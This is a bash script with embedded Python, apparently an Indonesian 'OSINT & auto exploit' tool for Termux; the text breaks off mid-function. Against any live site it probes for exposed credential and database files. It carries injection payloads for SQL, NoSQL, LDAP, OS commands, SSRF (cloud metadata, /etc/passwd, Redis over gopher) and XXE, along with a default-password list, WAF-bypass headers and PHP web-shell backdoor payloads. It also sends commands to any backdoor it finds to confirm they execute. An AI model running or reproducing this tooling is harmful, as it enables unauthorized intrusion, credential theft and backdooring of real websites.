#!/usr/bin/env bash
# ================================================================
#  GRADA CYBER - WEB OSINT & AUTO EXPLOIT (TERMUX)
#  Developer : ZEKAI
#  Org       : GRADA SIBER NUSANTARA
#  Desc      : Thread-safe, adaptive, anti-false-positive,
#              verified exploit, live output, grada_cyber report
#  Usage     : bash webosint-termux.sh
# ================================================================

set -o pipefail

R='\033[91m'; G='\033[92m'; Y='\033[93m'; B='\033[94m'
M='\033[95m'; C='\033[96m'; W='\033[97m'; D='\033[2m'; X='\033[0m'

AUTHOR="ZEKAI"
ORG="GRADA SIBER NUSANTARA"
OUTDIR="webosint_out"
REPORT="grada_cyber"
MAX_PAGES=80
WORKERS=8
DELAY=0.35
TIMEOUT=12
KEYWORDS="admin,login,password,secret,token,api,key,config,backup,database,user,email,passwd,root,upload,news,berita,dashboard,cpanel,member,pengguna,shell,cmd,exec,jwt,session,auth,oauth"

mkdir -p "$OUTDIR"
chmod 700 "$OUTDIR" 2>/dev/null || true
for f in leaks urls keyword_hits extras github admin_leaks database_dump exploit_log verified_data backdoor_shell bug_report waf_bypass advanced_injection developer_found creds_found unverified; do
    : > "$OUTDIR/${f}.txt"
    chmod 600 "$OUTDIR/${f}.txt" 2>/dev/null || true
done
: > "$REPORT"
: > "$OUTDIR/grada_cyber.txt"
chmod 600 "$REPORT" "$OUTDIR/grada_cyber.txt" 2>/dev/null || true

banner() {
cat <<'EOF'
                       ⢀⣀⣤⣤⡶⠶⠶⠟⠛⠛⠛⠛⠛⠛⠛⠛⠛⠷⠶⠶⣶⣤⣄⣀⡀
      ⠂           ⢀⣠⣤⡶⠟⠛⠉⣁ ⢠⣤⣴⠶ ⣶⡶⢶⣶  ⢀⣶⡄⢀⣤ ⣀⡉⠙⠛⠷⣶⣤⣀
               ⣀⣴⡾⠟⠉⢁⣠⠐⣶⡟⢻⣷⠈⣿⡶⠶ ⢿⡷⣾⡟  ⢸⡿⣿⣼⡟⢠⣿⠁⣰⡖⢀⣀⡈⠙⠻⢶⣄⡀
            ⢀⣴⡾⠋⠁⣠⡴⣶⠄⢻⣇⠸⣿⠋⣹⣧⢹⡷⠶⠆⠸⠃⠈⠛  ⠺⠇⠸⢿⠇⣾⣇⣠⣿⠁⢾⣏⠻⡷  ⠉⠻⢶⣄
          ⣠⣶⠟⠁  ⠘⢿⣦⠶⢿⣆⢻⡦⠙⠛⠉⠁⣀⡀⣄⢤⢰⢰⢠⣖⠆⢶⠆ ⣤⢀⢀⠈⠉⠛⠁⢾⣦⣹⡷ ⣠⡶⣷⠆ ⠙⢷⣦⡀
        ⣠⡾⠋ ⣴⣶⣄⡀  ⠰⣶⠟⠋ ⢀⡤⡔⣦⣇⠙⡇⢹⡘⡾⠸⠷⠮⠇⠾ ⢠⣧⢿⢧⢻⡷⡖⣄⡀⠈⠉⠰⠟⠿⣴⡟ ⣠⣶ ⠙⢻⣦⡀
      ⢠⣾⠏⢀⣠⡀⠈⢿⣭⡿⢷⠆  ⢠⡀⢿⣆⢳⣰⠜⠊⠃⠉           ⠈⠉⠙⠛⢿⢯⠎⣵⢆⡄ ⠐⠿⣠⡾⢻⡟⣠⡶ ⠙⢷⣄
     ⣴⡟⠁⣠⣿⠋⠻⣷⣌⠿⠂⢀⣤⡦⠈⢷⡻⡜⠋⠁                     ⠈⠙⠺⣫⡾⠁⢠⣄⠈ ⣿⡿⠋ ⢹⣦⡀⠻⣧⡀
   ⢀⣾⠏  ⠈⠛⢷⣤⣼⠟ ⣰⡟⢋⣸⡆ ⠁               ⣀            ⠁⡼⣄⠙⢷⣄⠉⢀⣠⡶⠟⠙⠗ ⠘⣷⡄
  ⢀⣾⠃ ⣼⣿⠷⣶⣤⡭⠋⢠⡾⠋⢀⣼⢻⡘⡄         ⢠⣴⠖⣒⠒⠒⢾⡿            ⡰⢱⢯⣦ ⠻⣦⡀⠉⣠⣤⣴⠶⣶⡄⠈⢿⡄
 ⢀⣾⠇ ⣀⠈⠛⢷⣟⡈⠁⣰⡟⠁ ⣸⡝⣆⠳⡈⢦⡀      ⡔⣪⣭⣭⣝⠄⠸⣀⣷          ⣠⠞⡡⢃⡼⣹⡄ ⠘⢷⡀⠈⢘⣷⡾⠋  ⠈⣿⡄
 ⣼⡏ ⣼⠟⢻⣦⣤⡝⠁⣰⡟   ⣿⠳⣌⠣⡈⠢⣈⠲⢤⣀   ⠙⠙⠛⢉⣇⣒⢆⠥⡽⣷      ⣀⠤⠚⡡⠞⡡⠊⡴⢫⣧  ⠈⢿⡄⠘⣋⣤⣶⠾⢿⡄⠘⣷
⢰⡿ ⠈⠻⢷⣾⣏⡉ ⢰⡟   ⠰⣯⠳⣌⠣⣌⠳⢌⠁⡐⠢⢉⣓⠦⣀ ⢀⣿⡿⢭⢯⢯⢝⣿⠄ ⢀⠴⣚⡉⠔⣂⠈⠤⢊⡠⢊⡠⢏⣿   ⠈⣿⡀⠈⣡⣿⣧⣼⡟ ⢹⣇
⣾⠇ ⣤⡄⣠⣬⣉⠃⢀⣿⠁   ⠸⣧⡑⢬⡑⠦⣍⡂ ⠤⢭⠠⠬⠅⠈⠢⣴⣿⣽⣳⣣⣃⣳⣛⣧⡔⠁⠨⠤ ⡭⠤ ⢒⡡⠔⣩⠔⣫⣿    ⠸⣧ ⢛⣁⣈⣀  ⠈⣿
⣿ ⢰⣿⣀⠛⢉⣿ ⣸⡇    ⢘⣟⢮⣓⠬⣉⡒⠄ ⠉⠥⠨⢍⣱⠖⠚⠓⠓⠓⠓⣷⠓⠒⠓⠚⠓⠒⣎⡁⠄⠬⠭ ⢐⣊⠭⢖⣫⢔⣿     ⣿⡄⠈⠹⣿⣛⣿⡷ ⢹
⡟ ⠈⠛⠛⠛⠿⠋ ⣿⠃     ⣿⣕⠪⢍⣒⠢⠥  ⠨⡄⠒⣼⢰   ⢰ ⢸⢀⠖⠭⡩⠲⡄⡧⠖⢠⠭  ⠔⣒⣪⠥⢒⣩⡏     ⢸⡇ ⡶⠟⠋⠁  ⢸
⡇        ⣿      ⠸⣮⣙⠒⠦⠭⠭⠅⠈⠩⢐⡈⢺ ⠺⣿⣿⣤⣤⣼⣴⣾⡖⢛⡒⠊⡗⢁⡂⠍ ⠬⠭⠤⠒⢚⣩⣾⠇     ⢸⡇       ⢸
⡇    ⡀   ⣿       ⠻⣾⢭⣙⣒⣒⣒⣒⡀⠁⠪⣺⣀⣀⡛⢹⡿⠿⠉⠿⢿⣇⣀⣀⣀⣗⠕⠈⢀⣒⣒⣒⣊⣉⢭⣶⠇      ⢸⡇   ⢀   ⢸
⣿  ⠤⣴⣷⡤⠄ ⢿⡆       ⠘⢿⣒⠶⠤⠐⣒⣊⢥⡢⢸⣩⡿⡩⢹⣿⠆⣀⡰⣿⡏⣭⣭⡉⡇⢔⠬⣑⡒⠂⠤⠶⣒⡿⠂       ⣼⡇ ⠠⣴⣿⣦⠄ ⢸
⣿⡀ ⠠⠟⠛⠧  ⢸⣧        ⠈⠛⢯⣭⠭⢒⣊⠥⢒⠽⣇⠹⡹⣋⠹⣿⣿⣿⢟⡜⠁⣼⢻⠯⡓⠭⣑⡲⠭⣭⡿⠋⠁       ⢀⣿   ⠼⠛⠳  ⣸
⢹⣇        ⢿⡄          ⠈⠛⠓⠶⠮⠵⣾⣟⢎⢀⡼⣫⢄⢙⢠⡎⢀⠼⡳⣳⣳⡮⠵⠶⠚⠛⠁          ⣼⠇       ⢀⣿
⠈⣿⡀       ⠘⣿⡄        ⣦⡀    ⢰⣓⡺⣿⡷⢌⡑⠿⢸⠨⢃⣫⢾⣿⢷⣛⡇    ⢀⣤⠄       ⣰⡟        ⣼⡏
 ⠸⣷        ⠈⢿⣄     ⠚⢖⠻⠙⣆⡀ ⢠⠎⣼⠟⠁⢀⡿⣞⠕⣞⢺⣻⠿⡀⠈⠻⣧⡙⡄ ⢀⣠⠋⠞⣲⠗     ⣴⠟        ⢰⡿
  ⠹⣧        ⠈⠻⣦⡀     ⠳⣤⣞⣩⠷⢓⣞⠁  ⡼⡌⢻⢪⡶⡕⠏⢠⢳  ⠈⢳⠊⠺⣉⣱⣄⡜⠁    ⢠⣾⠋        ⢠⣿⠁
   ⠹⣧⡀    ⢀⣴⣷⠄⠙⢿⣦⡀    ⠈⠙⢿⣟⢡⣙⡲⢤⣰⡣⢸⢸⢸⠉⡇⡅⠃⢎⣇⡠⢔⣋⠭⣺⡿⠋⠋    ⢀⣴⠟⠁⣠⣶⠄     ⢠⡿⠁
    ⠙⣷⡄ ⢠⣶⡿⢿⣅⣀⣴⣄⠙⠻⣦⣀     ⠈⠑⠮⣄⡃⠦⡍⡍⢚⠚⡒⠓⣓⡋⠉⠰⢴⣨⠴⠚⠁     ⣀⣴⠟⠁⢠⣾⢿⣷⣄    ⣰⡿⠁
     ⠈⢿⣆ ⠋ ⣀⣿⡿⠋  ⢠⡈⠛⢷⣤⣀      ⡼⢉⠖⡲⠮⠤⠤⠤⠬⢶⠒⣟⢫      ⣀⣤⡾⠛⢁⣠⣶⡄⠁ ⠙⠻⣷⠆⢀⣾⠟
       ⠙⢷⣄⠈⠻⠋ ⢀⣤⣾⠟⣿⡗ ⠈⠙⠳⢶⣤⣀⡀ ⠉⠙⠚⠧⠚⡦⠛⢴⠗⠼⠓⠋⠉⠁ ⣀⣤⣴⠞⠋⢁⡀⢰⣿⣋⣨⣶⣶⡄  ⢀⣴⡟⠁
         ⠻⢷⣄ ⠲⠿⠟⢷⣴⣿⠁ ⢠⣶⣶⣤⣈⠉⠛⠻⠶⢶⣤⣤⣤⣤⣤⣤⣤⣤⣤⣶⠶⠿⠛⠋⠁⢠⣴⠈⢻⣷⡀⠙⢛⣉⣠⡿⠏⢀⣴⡿⠋
           ⠙⢷⣄⡀ ⠠⣿⡏ ⢠⣿⠏ ⠹⢿⠇⢀⣶⡆⢀⣠⣤ ⣈⣉⣉⣀⣀ ⣤⣄⠐⢾⣷⡀⢸⣿  ⢻⣷⣄⠈⠛⠋⣀⣴⠟⠋
             ⠉⠻⢶⣄⡀⠁ ⢻⣿⣤⣠⣦⡄ ⢸⣿⣷⣿⠋⠁ ⠉⢹⣿⡋⠉ ⢻⣿  ⠹⣿⣬⣿⡀  ⠛⠉⢀⣴⡾⠛⠁
                ⠉⠛⠷⣦⣄⡀⠉⠛⠋ ⢀⣿⡟⠙⣿⣆   ⢸⣿⡇  ⠸⣿⡆  ⠈⠟⠛⠁⣀⣠⣴⠾⠛⠁
                    ⠉⠛⠻⢶⣦⣤⣀⡀⠁ ⠘⠛⠃  ⠘⠛⠃   ⠉⠉⣀⣀⣤⣴⠶⠟⠛⠉
                         ⠉⠉⠛⠛⠻⠷⠶⠶⠶⣶⣶⣶⡶⠶⠶⠾⠟⠛⠛⠉⠉
EOF
echo ""
echo -e "${M}  GRADA CYBER ULTIMATE (TERMUX)  |  ${ORG}  |  Dev: ${AUTHOR}${X}"
echo -e "${D}  ------------------------------------------------------------${X}"
echo ""
}

log() {
    local tag="$1"; local msg="$2"; local col="${3:-}"
    printf "${D}%s${X} %b[%s]%b %s\n" "$(date +%H:%M:%S)" "$col" "$tag" "$X" "$msg"
}

check_deps_termux() {
    log "CHECK" "memeriksa dependencies Termux..." "$C"
    local need_pkg=()
    command -v curl >/dev/null 2>&1 || need_pkg+=("curl")
    command -v python3 >/dev/null 2>&1 || need_pkg+=("python")
    command -v git >/dev/null 2>&1 || need_pkg+=("git")
    command -v openssl >/dev/null 2>&1 || need_pkg+=("openssl")
    command -v jq >/dev/null 2>&1 || need_pkg+=("jq")

    if [ ${#need_pkg[@]} -gt 0 ]; then
        log "PKG" "install: ${need_pkg[*]}" "$Y"
        pkg update -y 2>/dev/null
        pkg install -y "${need_pkg[@]}" 2>/dev/null
    fi

    local need_pip=()
    python3 -c "import requests" 2>/dev/null || need_pip+=("requests")
    python3 -c "import bs4" 2>/dev/null || need_pip+=("beautifulsoup4")
    python3 -c "import urllib3" 2>/dev/null || need_pip+=("urllib3")
    python3 -c "import lxml" 2>/dev/null || need_pip+=("lxml")

    if [ ${#need_pip[@]} -gt 0 ]; then
        log "PIP" "install: ${need_pip[*]}" "$Y"
        pip3 install --quiet --break-system-packages "${need_pip[@]}" 2>/dev/null || \
        pip install --quiet "${need_pip[@]}" 2>/dev/null || \
        python3 -m pip install --quiet "${need_pip[@]}" 2>/dev/null
    fi

    python3 -c "import requests,bs4,urllib3" 2>/dev/null || {
        log "DEP" "gagal install python deps" "$R"
        exit 1
    }
    log "CHECK" "semua dependencies OK" "$G"
}

ask_target() {
    echo -e "${C}  [?] Masukkan link target (contoh: https://gradasibernusantara.go.id)${X}"
    echo -e "${D}      Format: http:// atau https:// ...${X}"
    echo ""
    while true; do
        read -r -p "  target> " TARGET
        TARGET="$(echo "$TARGET" | tr -d '[:space:]')"
        if [ -z "$TARGET" ]; then
            echo -e "${R}  [!] tidak boleh kosong${X}"
            continue
        fi
        if [[ ! "$TARGET" =~ ^https?:// ]]; then
            if [[ "$TARGET" =~ ^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,} ]]; then
                TARGET="https://$TARGET"
                echo -e "${D}  [i] auto -> $TARGET${X}"
            else
                echo -e "${R}  [!] format tidak valid${X}"
                continue
            fi
        fi
        break
    done

    log "PING" "cek koneksi target..." "$C"
    local code
    code=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 8 --max-time 15 -L "$TARGET" 2>/dev/null)
    if [ "$code" = "000" ] || [ -z "$code" ]; then
        echo -e "${R}  [X] TARGET TIDAK BISA DIKUNJUNGI (TIMEOUT / DOWN / FIREWALL)${X}"
        echo -e "${R}  [X] ${TARGET} -> status: ${code:-000}${X}"
        echo ""
    else
        echo -e "${G}  [✓] TARGET BISA DIKUNJUNGI (HTTP ${code})${X}"
        echo ""
    fi

    echo -e "${G}  [+] target  : ${TARGET}${X}"
    echo -e "${G}  [+] report  : ./${REPORT}${X}"
    echo -e "${G}  [+] outdir  : ./${OUTDIR}/${X}"
    echo -e "${G}  [+] mode    : VERIFIED + THREAD-SAFE + ADAPTIVE${X}"
    echo ""
}

run_engine() {
python3 - "$TARGET" "$OUTDIR" "$MAX_PAGES" "$WORKERS" "$DELAY" "$KEYWORDS" "$REPORT" "$TIMEOUT" <<'PYEOF'
import sys, os, re, time, random, json, threading
from datetime import datetime
from urllib.parse import urljoin, urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings("ignore")

TARGET, OUTDIR, MAX_PAGES, WORKERS, DELAY, KEYWORDS, REPORT, TIMEOUT = sys.argv[1:9]
MAX_PAGES = int(MAX_PAGES); WORKERS = int(WORKERS); DELAY = float(DELAY); TIMEOUT = int(TIMEOUT)
KEYWORDS = [k.strip().lower() for k in KEYWORDS.split(",") if k.strip()]

C = {"R":"\033[91m","G":"\033[92m","Y":"\033[93m","B":"\033[94m",
     "M":"\033[95m","C":"\033[96m","W":"\033[97m","D":"\033[2m","X":"\033[0m"}

def log(tag, msg, col=""):
    print(f"{C['D']}{datetime.now().strftime('%H:%M:%S')}{C['X']} {col}[{tag}]{C['X']} {msg}", flush=True)

UAS = [
    "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
]

PATHS = [
    "/.env","/.git/config","/.git/HEAD","/.svn/entries",
    "/config.php","/wp-config.php","/configuration.php",
    "/backup.zip","/backup.tar.gz","/db.sql","/dump.sql",
    "/.htaccess","/.htpasswd","/server-status","/server-info",
    "/phpinfo.php","/info.php","/.DS_Store","/composer.json",
    "/package.json","/.aws/credentials","/.dockerignore",
    "/debug.log","/error.log","/access.log",
    "/admin/","/administrator/","/manager/html",
    "/api/","/api/v1/","/swagger.json","/openapi.json",
    "/robots.txt","/sitemap.xml","/crossdomain.xml",
    "/.well-known/security.txt","/README.md",
    "/dashboard/","/admin/dashboard/","/admin/login/","/admin/index.php",
    "/administrator/index.php","/wp-admin/","/wp-login.php",
    "/cpanel/","/webmail/","/upload/","/uploads/",
    "/news/","/berita/","/admin/news/","/admin/upload/",
    "/panel/","/controlpanel/","/manage/","/manager/",
    "/user/","/users/","/member/","/members/",
    "/db.sql.gz","/database.sql","/backup.sql","/site.sql",
    "/user_db.sql","/users.sql","/data.sql",
    "/shell.php","/cmd.php","/eval.php","/backdoor.php",
    "/upload.php","/filemanager/","/elfinder/","/ckfinder/",
    "/phpmyadmin/","/pma/","/myadmin/","/mysql/",
    "/test.php","/info.php","/phpinfo.php","/.well-known/",
    "/config.bak","/web.config","/appsettings.json",
    "/.docker-compose.yml","/docker-compose.yml","/.dockerenv",
    "/vendor/","/vendor/autoload.php","/storage/logs/laravel.log",
    "/actuator/","/actuator/env","/actuator/heapdump",
    "/graphql","/graphiql","/api/graphql",
    "/.well-known/openid-configuration",
    "/api/user","/api/users","/api/admin","/api/login","/api/register",
    "/api/v1/user","/api/v1/users","/api/v1/admin","/api/v1/login",
    "/rest/user","/rest/admin","/jwt","/token","/auth",
    "/.svn/","/.hg/","/.bzr/",
    "/web.config.bak","/config.inc.php","/local_settings.py",
    "/settings.py","/database.yml","/credentials.json",
    "/service-account.json","/firebase.json",
    "/.github/workflows/","/.gitlab-ci.yml",
]

SIGS = {
    "/.env":["APP_KEY","DB_PASSWORD","DB_HOST","SECRET"],
    "/.git/config":["[core]","repositoryformatversion"],
    "/.git/HEAD":["ref:","refs/heads"],
    "/wp-config.php":["DB_NAME","DB_PASSWORD"],
    "/config.php":["password","dbname"],
    "/composer.json":["require","name"],
    "/package.json":["dependencies","name"],
    "/.aws/credentials":["aws_access_key_id","aws_secret_access_key"],
    "/phpinfo.php":["PHP Version","php.ini"],
    "/info.php":["PHP Version","php.ini"],
    "/debug.log":["error","warning","stack"],
    "/error.log":["error","warning","stack"],
    "/swagger.json":["swagger","paths","openapi"],
    "/openapi.json":["openapi","paths"],
    "/server-status":["Apache Server Status","requests currently"],
    "/.htpasswd":[":"],
    "/db.sql":["INSERT INTO","CREATE TABLE"],
    "/dump.sql":["INSERT INTO","CREATE TABLE"],
    "/backup.sql":["INSERT INTO","CREATE TABLE"],
    "/database.sql":["INSERT INTO","CREATE TABLE"],
    "/user_db.sql":["INSERT INTO","CREATE TABLE"],
    "/users.sql":["INSERT INTO","CREATE TABLE"],
    "/data.sql":["INSERT INTO","CREATE TABLE"],
    "/actuator/env":["spring","activeProfiles"],
    "/actuator/heapdump":["JAVA PROFILE"],
    "/credentials.json":["private_key","client_email"],
    "/service-account.json":["private_key","client_email"],
    "/local_settings.py":["DATABASES","SECRET_KEY"],
    "/database.yml":["adapter","database"],
    "/settings.py":["SECRET_KEY","DATABASES"],
    "/config.inc.php":["dbpass","dbuser"],
}

XSS_PAYLOAD = "<xssprobe>ZEKAI</xssprobe>"
SQLI_PAYLOAD = "'"
SQLI_ERRORS = ["you have an error in your sql syntax","warning: mysql","unclosed quotation mark",
               "quoted string not properly terminated","pg_query","sqlite error","ora-0"]

NOSQL_PAYLOADS = ['{"$ne": ""}','{"$gt": ""}','{"$regex": ".*"}','{"$where": "1==1"}']
NOSQL_ERRORS = ["mongoerror","bson","e11000","mongodb","cast to objectid"]
LDAP_PAYLOADS = ["*)(uid=*))(|(uid=*", "admin)(&)", "*()|&", "*)(|(password=*))"]
LDAP_ERRORS = ["ldap","invalid dn syntax","ldap_search","ldap_bind"]
RCE_PAYLOADS = [";id", "|id", "&&id", "`id`", "$(id)", ";whoami", "|whoami"]
RCE_MARKERS = ["uid=", "gid=", "root", "www-data", "nobody"]
SSRF_PAYLOADS = ["http://127.0.0.1","http://localhost","http://169.254.169.254/latest/meta-data/","file:///etc/passwd","gopher://127.0.0.1:6379/_INFO"]
SSRF_MARKERS = ["root:x:0:0","meta-data","ami-id","redis_version"]
XXE_PAYLOAD = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'

CREDS = [("admin","admin"),("admin","password"),("admin","123456"),("admin","admin123"),
         ("admin","admin1234"),("admin","root"),("administrator","administrator"),
         ("administrator","password"),("administrator","admin"),("root","root"),
         ("root","toor"),("root","password"),("user","user"),("test","test"),
         ("admin","qwerty"),("admin","letmein"),("admin","welcome"),
         ("admin","admin@123"),("admin","P@ssw0rd"),("admin","Password1")]

PHP2SHELL_PAYLOADS = {
    "php_eval": "<?php eval($_POST['cmd']); ?>",
    "php_system": "<?php system($_GET['cmd']); ?>",
    "php_passthru": "<?php passthru($_REQUEST['c']); ?>",
    "php_shell_exec": "<?php echo shell_exec($_GET['x']); ?>",
    "php_backdoor": "<?php if(isset($_GET['k'])){eval($_GET['k']);} ?>",
    "php_polyglot": "GIF89a<?php system($_GET['c']); ?>",
}

WAF_HEADERS = [
    {"X-Forwarded-For":"127.0.0.1"},{"X-Originating-IP":"127.0.0.1"},
    {"X-Remote-IP":"127.0.0.1"},{"X-Remote-Addr":"127.0.0.1"},
    {"X-Client-IP":"127.0.0.1"},{"X-Real-IP":"127.0.0.1"},
    {"X-Original-URL":"/admin"},{"X-Rewrite-URL":"/admin"},
    {"X-Custom-IP-Authorization":"127.0.0.1"},
]

# ---- THREAD-LOCAL SESSION ----
_tls = threading.local()
def get_sess():
    s = getattr(_tls, "sess", None)
    if s is None:
        s = requests.Session()
        retry = Retry(total=2, backoff_factor=0.5,
                      status_forcelist=[429,500,502,503,504],
                      allowed_methods=["GET","HEAD"])
        a = HTTPAdapter(max_retries=retry, pool_connections=8, pool_maxsize=8)
        s.mount("http://", a); s.mount("https://", a)
        s.headers.update({"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                          "Accept-Language":"en-US,en;q=0.9,id;q=0.8","Connection":"keep-alive"})
        _tls.sess = s
    return s

# ---- ADAPTIVE DELAY ----
_delay_lock = threading.Lock()
_current_delay = DELAY
def note_status(code):
    global _current_delay
    if code in (429, 503):
        with _delay_lock:
            _current_delay = min(_current_delay * 2, 2.0)
            log("BACKOFF", f"delay dinaikkan -> {_current_delay:.2f}s", C["Y"])

def safe_get(url, **kw):
    s = get_sess()
    s.headers["User-Agent"] = random.choice(UAS)
    if _current_delay: time.sleep(_current_delay + random.uniform(0, 0.1))
    kw.setdefault("timeout", TIMEOUT); kw.setdefault("allow_redirects", True)
    try:
        r = s.get(url, **kw)
        note_status(r.status_code)
        return r
    except requests.RequestException:
        return None

def safe_post(url, data, **kw):
    s = get_sess()
    s.headers["User-Agent"] = random.choice(UAS)
    if _current_delay: time.sleep(_current_delay + random.uniform(0, 0.1))
    kw.setdefault("timeout", TIMEOUT); kw.setdefault("allow_redirects", True)
    try:
        r = s.post(url, data=data, **kw)
        note_status(r.status_code)
        return r
    except requests.RequestException:
        return None

base_u = urlparse(TARGET)
BASE = f"{base_u.scheme or 'https'}://{base_u.netloc}"
HOST = base_u.netloc
visited = set()
leaks = []; kw_hits = []; emails = set(); params = set()
forms = []; js_files = set(); reflections = []; sqli = []
nosqli = []; ldapi = []; rce = []; ssrf = []; xxe = []
admin_leaks = []; db_dumps = []; verified = []
backdoors = []; bug_report = []; shell_uploads = []
waf_bypass = []; site_up = False; waf_detected = None
creds_found = []; unverified = []

LOCK = threading.Lock()
def write_locked(fh, text):
    with LOCK:
        fh.write(text); fh.flush()

f_leak = open(f"{OUTDIR}/leaks.txt","w",encoding="utf-8")
f_urls = open(f"{OUTDIR}/urls.txt","w",encoding="utf-8")
f_kw   = open(f"{OUTDIR}/keyword_hits.txt","w",encoding="utf-8")
f_ex   = open(f"{OUTDIR}/extras.txt","w",encoding="utf-8")
f_adm  = open(f"{OUTDIR}/admin_leaks.txt","w",encoding="utf-8")
f_db   = open(f"{OUTDIR}/database_dump.txt","w",encoding="utf-8")
f_exp  = open(f"{OUTDIR}/exploit_log.txt","w",encoding="utf-8")
f_ver  = open(f"{OUTDIR}/verified_data.txt","w",encoding="utf-8")
f_bd   = open(f"{OUTDIR}/backdoor_shell.txt","w",encoding="utf-8")
f_bug  = open(f"{OUTDIR}/bug_report.txt","w",encoding="utf-8")
f_waf  = open(f"{OUTDIR}/waf_bypass.txt","w",encoding="utf-8")
f_adv  = open(f"{OUTDIR}/advanced_injection.txt","w",encoding="utf-8")
f_cred = open(f"{OUTDIR}/creds_found.txt","w",encoding="utf-8")
f_unv  = open(f"{OUTDIR}/unverified.txt","w",encoding="utf-8")
f_rep  = open(REPORT,"w",encoding="utf-8")

def rep(text): write_locked(f_rep, text)
def live(col, tag, msg):
    print(f"  {col}[{tag}]{C['X']} {msg}", flush=True)
    rep(f"[{tag}] {msg}\n")

def norm(u):
    p = urlparse(u); return f"{p.scheme}://{p.netloc.lower()}{p.path or '/'}"

# ---- VALIDATORS ----
def verify_db_strict(data):
    score = 0; reasons = []
    tables = re.findall(r"CREATE TABLE\s+`?(\w+)`?", data, re.I)
    inserts = re.findall(r"INSERT INTO\s+`?(\w+)`?", data, re.I)
    if tables: score += 2; reasons.append(f"tables={len(tables)}")
    if inserts: score += 2; reasons.append(f"inserts={len(inserts)}")
    if len(tables) >= 2 and len(inserts) >= 1: score += 2; reasons.append("multi-table")
    if re.search(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", data): score += 1; reasons.append("email")
    if re.search(r"password|passwd", data, re.I): score += 1; reasons.append("password-field")
    if len(data) > 500: score += 1; reasons.append("size>500")
    return score >= 5, score, reasons

def is_real_xss(text, payload):
    if payload not in text: return False
    if re.search(r"<script[^>]*>.*?" + re.escape(payload), text, re.S|re.I): return True
    if re.search(r"=\s*[\"']?[^\"'>]*" + re.escape(payload), text, re.I): return True
    return False

def is_real_sqli(base_resp, payload_resp):
    if not payload_resp: return False, ""
    t = payload_resp.text.lower()
    if any(e in t for e in SQLI_ERRORS): return True, "error-based"
    if base_resp and base_resp.text:
        l1 = len(base_resp.text); l2 = len(payload_resp.text)
        if abs(l1 - l2) > 200 and base_resp.status_code == payload_resp.status_code:
            return True, f"bool-diff({l1} vs {l2})"
    return False, ""

def is_real_admin_leak(r):
    # 1) status & size
    if not r or r.status_code not in (200,206): return False, "status"
    t = r.text.lower()
    if len(t) < 800: return False, "too-small"
    # 2) bukan form login aktif
    has_pass = '<input' in t and 'type="password"' in t
    has_form_login = has_pass and ('login' in t or 'signin' in t or 'masuk' in t)
    if has_form_login: return False, "login-form-present"
    # 3) minimal 2 indikator dashboard nyata
    markers = [
        "logout","log out","sign out","keluar","admin panel","panel admin",
        "manage user","upload berita","upload news","tambah berita",
        "dashboard admin","admin dashboard","user management","manajemen user"
    ]
    found = [m for m in markers if m in t]
    if len(found) < 2: return False, f"only-{len(found)}-markers"
    # 4) cek link navigasi admin
    has_admin_nav = bool(re.search(r'href=["\'][^"\']*(admin|dashboard|panel|manage)[^"\']*["\']', t))
    if not has_admin_nav: return False, "no-admin-nav"
    return True, f"markers={found[:2]}"

def is_real_backdoor(url, r):
    # 1) status harus 200
    if not r or r.status_code != 200: return False, "status"
    ct = (r.headers.get("Content-Type","") or "").lower()
    body = r.text[:20000]
    # 2) harus ada kode php + fungsi berbahaya
    if "<?php" not in body.lower(): return False, "no-php-tag"
    dangerous = ["eval(", "system(", "shell_exec(", "passthru(", "exec(", "popen("]
    if not any(d in body.lower() for d in dangerous): return False, "no-dangerous-fn"
    # 3) eksekusi proof: kirim cmd=echo+TOKEN
    token = "ZEKAI_PROOF_" + str(random.randint(10000,99999))
    try:
        s = get_sess()
        probe = safe_get(url, params={"cmd": f"echo {token}", "c": f"echo {token}", "x": f"echo {token}"}, timeout=TIMEOUT)
        if probe and token in probe.text:
            return True, f"exec-proof token={token}"
    except Exception:
        pass
    return False, "no-exec-proof"

def bug_scan(url, r):
    issues = []
    if "X-Powered-By" in r.headers: issues.append(f"X-Powered-By={r.headers['X-Powered-By']}")
    if "directory listing" in r.text.lower(): issues.append("directory-listing")
    if "phpinfo()" in r.text.lower(): issues.append("phpinfo-exposed")
    if "index of /" in r.text.lower(): issues.append("index-of")
    if "set-cookie" in r.headers and "httponly" not in r.headers.get("set-cookie","").lower():
        issues.append("cookie-no-httponly")
    if "content-security-policy" not in {k.lower() for k in r.headers}:
        issues.append("missing-csp")
    for i in issues:
        bug_report.append((url, i))
        write_locked(f_bug, f"{url} -> {i}\n")

rep(f"# GRADA CYBER REPORT\n")
rep(f"# Target : {TARGET}\n")
rep(f"# Time   : {datetime.now()}\n")

log("PING", f"cek target {BASE}...", C["C"])
r0 = safe_get(TARGET)
if r0 and r0.status_code < 500:
    site_up = True
    log("STATUS", f"[✓] {BASE} ONLINE (HTTP {r0.status_code})", C["G"])
    rep(f"# Status : ONLINE (HTTP {r0.status_code})\n\n")
    h = {k.lower():v for k,v in r0.headers.items()}
    srv = h.get("server","").lower()
    if "cloudflare" in srv or "cf-ray" in h: waf_detected = "Cloudflare"
    elif "akamai" in srv: waf_detected = "Akamai"
    elif "sucuri" in srv: waf_detected = "Sucuri"
    if waf_detected:
        log("WAF", f"[!] {waf_detected}", C["Y"])
        rep(f"[WAF] {waf_detected}\n")
else:
    site_up = False
    log("STATUS", f"[X] {BASE} TIDAK BISA DIKUNJUNGI", C["R"])
    rep(f"# Status : OFFLINE\n\n")

def probe_one(path):
    url = BASE.rstrip("/") + path
    r = safe_get(url, allow_redirects=False)
